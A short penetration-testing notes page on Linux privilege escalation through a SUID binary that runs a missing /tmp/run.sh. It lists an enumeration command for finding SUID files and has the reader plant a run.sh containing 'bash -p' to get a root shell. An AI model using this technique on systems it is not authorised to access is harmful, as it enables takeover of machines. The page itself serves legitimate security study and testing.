---
title: "SUID Missing File Abuse | Linux Privilege Escalation"
description: >-
  SUID Binary (Missing File) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID Missing File

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID Binary (Missing File)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples
#### Privilege escalation check for files with SUID rights:

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (1775).png" alt=""><figcaption></figcaption></figure>

Run a binary looking for a "run.sh" file in the /tmp directory without a specific route.

<figure><img src="../../.gitbook/assets/image (1776).png" alt=""><figcaption></figcaption></figure>

#### Create the "run.sh" file in /tmp with the following content to get a root shell:

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (1777).png" alt=""><figcaption></figcaption></figure>
